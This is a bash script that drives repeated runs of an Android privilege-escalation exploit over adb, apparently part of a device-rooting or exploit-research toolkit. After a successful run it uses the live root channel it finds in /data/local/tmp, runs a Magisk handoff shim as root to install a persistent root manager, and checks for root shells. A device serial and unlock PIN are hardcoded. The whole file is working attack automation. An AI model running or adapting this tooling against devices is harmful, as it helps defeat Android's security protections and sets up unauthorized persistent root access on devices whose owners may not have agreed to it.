#!/usr/bin/env bash
# afu-magisk-hunt.sh [N] -- up to N AFU attempts of the SHELL-domain delivery route with the
# Magisk handoff ENABLED in the recipe, stopping at the first DOORS-OPEN and reporting the
# handoff.  Rationale (2026-10-09): load_recipe_file() setenv()s EVERY recipe key, so the
# payload's post-root script sees GHOSTLOCK_HANDOFF and the keys the shim needs -- i.e. the
# Magisk handoff can be driven from the recipe alone, no code change.  The exploit itself is
# a ~20% lottery, so this hunts rather than assumes.
#
# Discipline: a ROOT-OWNED stray is the RESULT (the live root channel), never garbage --
# afu-shot.sh refuses to reboot it; this driver stops on it and USES it.
set -u
export MSYS_NO_PATHCONV=1
S="${SERIAL:--s C101X36101815}"
N="${1:-8}"
BIN="${BIN:-gl225}"
RK="${RUNNER_ENV:-GHOSTLOCK_CORE=3;GHOSTLOCK_HANDOFF=magisk;GHOSTLOCK_MAGISK_HOME=/data/adb/magisk;GHOSTLOCK_MAGISK_APPLY_POLICY=1;GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk;GHOSTLOCK_MAGISK_PROTECT_BOOT=1}"
OUT="afumagisk-$(date '+%m%d_%H%M%S')"; mkdir -p "$OUT"
sh_(){ timeout 30 adb $S shell "$1" 2>&1 | tr -d '\r'; }

echo "EXTRA_KV='$RK'" | tee "$OUT/run.txt"
for i in $(seq 1 "$N"); do
  echo "=== attempt $i/$N ===" | tee -a "$OUT/run.txt"
  EXTRA_KV="$RK" UNLOCK_PIN=8848 BIN="$BIN" WAIT=420 bash afu-shot.sh slot1 2>&1 | tr -d '\r' \
    | tee "$OUT/attempt-$i.log" | grep -E "^\[(verdict|keep|stray|out)\]" | tee -a "$OUT/run.txt"
  v="$(grep -m1 '\[verdict\]' "$OUT/attempt-$i.log")"
  d="$(grep -m1 '^\[out\]' "$OUT/attempt-$i.log" | awk '{print $2}')"
  echo "  dir=$d" | tee -a "$OUT/run.txt"
  case "$v" in
    *DOORS-OPEN*|*keep*|*exit\ 8*)
      echo "  *** stopping: $v" | tee -a "$OUT/run.txt"
      echo "  --- handoff evidence in the payload log ---" | tee -a "$OUT/run.txt"
      grep -aiE "magisk|handoff|ksud|root manager|doors open|root channel" "$d/gl.log" 2>/dev/null | head -25 | tee -a "$OUT/run.txt"
      echo "  --- live root channel? ---" | tee -a "$OUT/run.txt"
      sh_ 'ls -l /data/local/tmp/su /data/local/tmp/glroot.sock /data/local/tmp/glroot.info 2>&1' | tee -a "$OUT/run.txt"
      echo "  --- ghostlock channel su ---" | tee -a "$OUT/run.txt"
      timeout 30 adb $S shell '/data/local/tmp/su -c "id" 2>&1; echo rc=$?' | tr -d '\r' | tee -a "$OUT/run.txt"
      echo "  --- running the app's Magisk shim (handoff) on the live root ---" | tee -a "$OUT/run.txt"
      HCMD='cd /data/local/tmp && GHOSTLOCK_HANDOFF=magisk GHOSTLOCK_HOME=/data/local/tmp GHOSTLOCK_MAGISK_HOME=/data/adb/magisk GHOSTLOCK_MAGISK_ASSEMBLER=/data/local/tmp/magisk_from_app.sh GHOSTLOCK_MAGISK_ENABLE=/data/local/tmp/magisk-enable.sh GHOSTLOCK_MAGISK_APPLY_POLICY=1 GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk sh /data/local/tmp/magisk --daemon; echo SHIMRC=$?'
      timeout 300 adb $S shell "/data/local/tmp/su -c \"$HCMD\"" 2>&1 | tr -d '\r' | tail -20 | tee -a "$OUT/run.txt"
      echo "  --- magiskd / magisk su ---" | tee -a "$OUT/run.txt"
      sh_ 'ps -A -o PID,USER,NAME,LABEL 2>/dev/null | grep -iE "magiskd|magisk"' | tee -a "$OUT/run.txt"
      timeout 30 adb $S shell 'MAGISKTMP=/debug_ramdisk /debug_ramdisk/magisk su -c "id" 2>&1; echo rc=$?' | tr -d '\r' | tee -a "$OUT/run.txt"
      break ;;
    *) echo "  (panic/give-up; next)" | tee -a "$OUT/run.txt" ;;
  esac
done
echo "OUT=$OUT"
